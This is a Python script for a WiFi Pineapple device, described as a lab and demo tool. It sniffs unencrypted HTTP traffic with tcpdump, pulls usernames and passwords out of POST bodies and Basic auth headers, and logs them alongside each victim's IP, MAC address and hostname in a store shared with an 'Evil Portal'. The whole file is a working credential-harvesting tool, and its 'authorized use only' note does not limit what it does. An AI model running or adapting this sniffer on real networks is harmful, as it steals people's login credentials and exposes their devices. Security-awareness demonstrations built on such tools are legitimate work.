#!/usr/bin/env python3
"""
RF5 WolfLab - passive cleartext HTTP credential sniffer (WiFi Pineapple MK7).

The DEFCON "real" wall of sheep: while the Pineapple routes client traffic, this
reads unencrypted HTTP (port 80) off an interface with tcpdump, extracts login
credentials from POST bodies and HTTP Basic auth, enriches them with the client's
MAC + hostname from the dnsmasq lease file, and appends them to the SAME shared
store the Evil Portal and the Wall use (source="sniff").

AUTHORIZED USE ONLY, in a controlled environment, with participants informed.
It captures nothing from HTTPS/TLS -- that is the whole lesson.

Zero exotic dependencies: needs python3 and tcpdump (`opkg install tcpdump`).
Best-effort text parsing of `tcpdump -A`; verify on the device. Run as root.

Usage:  python3 wolf-sniff.py -i br-lan
"""
import argparse
import base64
import json
import os
import re
import signal
import subprocess
import sys
import time
from datetime import datetime, timezone
from urllib.parse import unquote_plus

WOLF_DIR = os.environ.get("WOLF_DIR", "/tmp/wolflab")
WOLF_LOG = os.path.join(WOLF_DIR, "sheep.jsonl")
WOLF_SEQ = os.path.join(WOLF_DIR, "seq")
WOLF_LEASES = os.environ.get("WOLF_LEASES", "/tmp/dhcp.leases")

USER_KEYS = ("username", "usuario", "user", "email", "correo", "login", "log", "uid", "j_username", "userid")
PASS_KEYS = ("password", "passwd", "contrasena", "contrasena", "clave", "pass", "pwd", "j_password", "pwd1")

HEADER_RE = re.compile(r"\bIP6?\s+(\d{1,3}(?:\.\d{1,3}){3})\.(\d+)\s+>\s+(\d{1,3}(?:\.\d{1,3}){3})\.(\d+):")
REQ_RE = re.compile(r"^(GET|POST|PUT|HEAD|DELETE|PATCH)\s+(\S+)\s+HTTP/", re.I)


def next_seq():
    os.makedirs(WOLF_DIR, exist_ok=True)
    try:
        import fcntl
        with open(WOLF_SEQ, "a+") as f:
            fcntl.flock(f, fcntl.LOCK_EX)
            f.seek(0)
            cur = f.read().strip()
            n = (int(cur) if cur.isdigit() else 0) + 1
            f.seek(0); f.truncate(); f.write(str(n)); f.flush()
            fcntl.flock(f, fcntl.LOCK_UN)
            return n
    except Exception:
        return int(time.time())


def lease_lookup(ip):
    mac, host = "", ""
    try:
        with open(WOLF_LEASES) as f:
            for line in f:
                p = line.split()
                if len(p) >= 4 and p[2] == ip:
                    mac = p[1].lower()
                    host = "" if p[3] == "*" else p[3]
                    break
    except Exception:
        pass
    return mac, host


def mac_random(mac):
    m = mac.replace(":", "").replace("-", "")
    try:
        return bool(int(m[:2], 16) & 0x02) if len(m) >= 2 else False
    except ValueError:
        return False


def sanitize(s, n):
    s = "".join(c for c in str(s) if 32 <= ord(c) < 127 or ord(c) > 160)
    return s.strip()[:n]


def find_creds(body):
    """Return (user, password) from a urlencoded or JSON body, or ('','')."""
    user = pw = ""
    low = body.lower()
    if not any(k in low for k in PASS_KEYS):
        return "", ""
    # urlencoded a=b&c=d
    pairs = {}
    for chunk in re.split(r"[&\r\n]+", body):
        if "=" in chunk:
            k, _, v = chunk.partition("=")
            pairs[k.strip().lower()] = unquote_plus(v.strip())
    # JSON "k":"v"
    for k, v in re.findall(r'"([^"]{1,32})"\s*:\s*"([^"]{0,64})"', body):
        pairs.setdefault(k.lower(), v)
    for k in USER_KEYS:
        if pairs.get(k):
            user = pairs[k]; break
    for k in PASS_KEYS:
        if pairs.get(k):
            pw = pairs[k]; break
    return user, pw


def parse_request(text):
    """From reassembled request text return dict or None if no credentials."""
    lines = text.replace("\r", "").split("\n")
    m = REQ_RE.match(lines[0].strip()) if lines else None
    if not m:
        # maybe the request line is not first; find it
        for i, ln in enumerate(lines):
            if REQ_RE.match(ln.strip()):
                lines = lines[i:]; m = REQ_RE.match(lines[0].strip()); break
    if not m:
        return None
    host = ua = auth = ""
    body_start = len(lines)
    for i, ln in enumerate(lines[1:], 1):
        if ln.strip() == "":
            body_start = i + 1; break
        low = ln.lower()
        if low.startswith("host:"):
            host = ln.split(":", 1)[1].strip()
        elif low.startswith("user-agent:"):
            ua = ln.split(":", 1)[1].strip()
        elif low.startswith("authorization:") and "basic" in low:
            auth = ln.split(None, 2)[-1].strip()
    user = pw = ""
    if auth:
        try:
            dec = base64.b64decode(auth + "===").decode("utf-8", "replace")
            if ":" in dec:
                user, pw = dec.split(":", 1)
        except Exception:
            pass
    if not pw:
        body = "\n".join(lines[body_start:])
        user2, pw2 = find_creds(body)
        user = user or user2; pw = pw or pw2
    if not pw:
        return None
    return {"host": host, "ua": ua, "user": user, "password": pw}


def emit(ip, info):
    mac, host = lease_lookup(ip)
    rec = {
        "ts": datetime.now(timezone.utc).isoformat(),
        "seq": next_seq(),
        "source": "sniff",
        "site": sanitize(info.get("host", ""), 64),
        "username": sanitize(info.get("user", ""), 64),
        "password": sanitize(info.get("password", ""), 64),
        "ip": ip,
        "mac": mac,
        "mac_random": mac_random(mac),
        "hostname": sanitize(host, 48),
        "ua": sanitize(info.get("ua", ""), 180),
        "lang": "",
        "ssid": "",
    }
    os.makedirs(WOLF_DIR, exist_ok=True)
    with open(WOLF_LOG, "a") as f:
        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print("[+] %s  %s / %s  @ %s" % (rec["ip"], rec["username"] or "(?)", rec["password"], rec["site"]), flush=True)


def run(iface, tcpdump):
    cmd = [tcpdump, "-i", iface, "-A", "-s", "0", "-l", "-nn", "tcp port 80"]
    print("[*] WolfLab sniffer:", " ".join(cmd), flush=True)
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            text=True, bufsize=1, errors="replace")
    buffers = {}   # srckey -> list[str] payload lines
    cur = None
    MAXBUF = 16384

    def flush_key(key):
        if key in buffers and buffers[key]:
            text = "\n".join(buffers[key])
            info = parse_request(text)
            if info:
                emit(key.split(":")[0], info)
            buffers[key] = []

    try:
        for line in proc.stdout:
            h = HEADER_RE.search(line)
            if h:
                # new packet: try to parse what the previous flow accumulated
                if cur:
                    flush_key(cur)
                cur = "%s:%s" % (h.group(1), h.group(2))
                buffers.setdefault(cur, [])
            elif cur:
                buffers[cur].append(line.rstrip("\n"))
                if sum(len(x) for x in buffers[cur]) > MAXBUF:
                    flush_key(cur)
    except KeyboardInterrupt:
        pass
    finally:
        proc.terminate()


def main():
    ap = argparse.ArgumentParser(description="RF5 WolfLab passive HTTP credential sniffer")
    ap.add_argument("-i", "--iface", default="br-lan", help="interface facing the clients (e.g. br-lan, wlan0)")
    ap.add_argument("--tcpdump", default="tcpdump", help="path to tcpdump")
    args = ap.parse_args()
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
    run(args.iface, args.tcpdump)


if __name__ == "__main__":
    main()
